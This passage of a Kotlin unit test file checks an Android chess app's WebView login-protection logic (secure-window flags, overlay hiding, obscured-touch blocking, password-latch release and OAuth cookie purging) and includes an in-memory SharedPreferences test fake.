        val popupSensitiveBeforeFirstFrame = InAppChessActivity.computeIsSensitiveAuthState(
            hasActiveOAuthPopup = true,
            pendingMainFrameAuthNavigation = false,
            isPasswordInputFocused = false,
            passwordSessionLatched = false,
            passwordLatchedInPopup = false,
            passwordCooldownActive = false,
            currentUrl = "https://www.chess.com/play/online"
        )
        assertTrue(popupSensitiveBeforeFirstFrame)
        assertTrue(InAppChessActivity.shouldKeepWindowFlagSecure(isLivestreamStealthActive = true, isSensitiveAuth = popupSensitiveBeforeFirstFrame))
        assertFalse(
            InAppChessActivity.shouldShowExternalLivestreamOverlays(
                isLivestreamStealthActive = true,
                activityVisible = true,
                hiddenByVolume = false,
                isSensitiveAuth = popupSensitiveBeforeFirstFrame
            )
        )
        assertTrue(
            InAppChessActivity.shouldBlockObscuredTouch(
                isLivestreamStealthActive = true,
                isSensitiveAuth = popupSensitiveBeforeFirstFrame,
                motionEventFlags = MotionEvent.FLAG_WINDOW_IS_OBSCURED
            )
        )

        val pendingLoadSensitiveBeforeFirstFrame = InAppChessActivity.computeIsSensitiveAuthState(
            hasActiveOAuthPopup = false,
            pendingMainFrameAuthNavigation = true,
            isPasswordInputFocused = false,
            passwordSessionLatched = false,
            passwordLatchedInPopup = false,
            passwordCooldownActive = false,
            currentUrl = "https://www.chess.com/play/online"
        )
        assertTrue(pendingLoadSensitiveBeforeFirstFrame)
        assertTrue(InAppChessActivity.shouldKeepWindowFlagSecure(isLivestreamStealthActive = true, isSensitiveAuth = pendingLoadSensitiveBeforeFirstFrame))

        // 3. HIGH-01: Password latch set inside popup (latchedOriginPath == null) or on /login releases cleanly on gameplay arrival
        assertTrue(
            "Popup password latch (null originPath) must release once popup closes on gameplay board",
            InAppChessActivity.shouldReleasePasswordLatchOnGameplay(
                passwordSessionLatched = true,
                hasActiveOAuthPopup = false,
                isPasswordFocused = false,
                latchedOriginPath = null,
                currentOriginPath = "www.chess.com/play/online",
                currentUrl = "https://www.chess.com/play/online"
            )
        )
        assertTrue(
            "Main-frame /login password latch must release when redirected to root gameplay homepage",
            InAppChessActivity.shouldReleasePasswordLatchOnGameplay(
                passwordSessionLatched = true,
                hasActiveOAuthPopup = false,
                isPasswordFocused = false,
                latchedOriginPath = "lichess.org/login",
                currentOriginPath = "lichess.org/",
                currentUrl = "https://lichess.org/"
            )
        )
        assertFalse(
            "Password latch must NOT release while OAuth popup is still open",
            InAppChessActivity.shouldReleasePasswordLatchOnGameplay(
                passwordSessionLatched = true,
                hasActiveOAuthPopup = true,
                isPasswordFocused = false,
                latchedOriginPath = null,
                currentOriginPath = "www.chess.com/play/online",
                currentUrl = "https://www.chess.com/play/online"
            )
        )

        // 4. HIGH-01: Deferred 1.5s OAuth cookie purge executes on gameplay arrival without being blocked by 20s cooldown
        assertFalse(
            InAppChessActivity.shouldExecuteDeferredOAuthCookiePurge(
                hasActiveOAuthPopup = true,
                isPasswordFocused = false,
                pendingMainFrameAuthNav = false,
                currentMainFrameUrl = "https://www.chess.com/play/online"
            )
        )
        assertFalse(
            InAppChessActivity.shouldExecuteDeferredOAuthCookiePurge(
                hasActiveOAuthPopup = false,
                isPasswordFocused = false,
                pendingMainFrameAuthNav = false,
                currentMainFrameUrl = "https://www.chess.com/callback/google"
            )
        )
        assertTrue(
            InAppChessActivity.shouldExecuteDeferredOAuthCookiePurge(
                hasActiveOAuthPopup = false,
                isPasswordFocused = false,
                pendingMainFrameAuthNav = false,
                currentMainFrameUrl = "https://www.chess.com/play/online"
            )
        )
    }

    private class InMemorySharedPreferences : SharedPreferences {
        private val data = LinkedHashMap<String, Any?>()

        override fun getAll(): MutableMap<String, *> = LinkedHashMap(data)
        override fun getString(key: String?, defValue: String?): String? = (data[key] as? String) ?: defValue

        @Suppress("UNCHECKED_CAST")
        override fun getStringSet(key: String?, defValues: MutableSet<String>?): MutableSet<String>? =
            (data[key] as? Set<String>)?.toMutableSet() ?: defValues

        override fun getInt(key: String?, defValue: Int): Int = (data[key] as? Int) ?: defValue
        override fun getLong(key: String?, defValue: Long): Long = (data[key] as? Long) ?: defValue
        override fun getFloat(key: String?, defValue: Float): Float = (data[key] as? Float) ?: defValue
        override fun getBoolean(key: String?, defValue: Boolean): Boolean = (data[key] as? Boolean) ?: defValue
        override fun contains(key: String?): Boolean = data.containsKey(key)
        override fun edit(): SharedPreferences.Editor = EditorImpl()
        override fun registerOnSharedPreferenceChangeListener(listener: SharedPreferences.OnSharedPreferenceChangeListener?) {}
        override fun unregisterOnSharedPreferenceChangeListener(listener: SharedPreferences.OnSharedPreferenceChangeListener?) {}

        private inner class EditorImpl : SharedPreferences.Editor {
            private val staged = LinkedHashMap<String, Any?>()
            private val removals = HashSet<String>()
            private var clearAll = false

            override fun putString(key: String, value: String?): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putStringSet(key: String, values: MutableSet<String>?): SharedPreferences.Editor =
                apply { staged[key] = values?.toSet() }
            override fun putInt(key: String, value: Int): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putLong(key: String, value: Long): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putFloat(key: String, value: Float): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putBoolean(key: String, value: Boolean): SharedPreferences.Editor = apply { staged[key] = value }
            override fun remove(key: String): SharedPreferences.Editor = apply { removals.add(key) }
            override fun clear(): SharedPreferences.Editor = apply { clearAll = true }
            override fun commit(): Boolean {
                apply()
                return true
            }
            override fun apply() {
                if (clearAll) data.clear()
                for (k in removals) data.remove(k)
                for ((k, v) in staged) {
                    if (v == null) data.remove(k) else data[k] = v
                }
            }
        }
    }
}
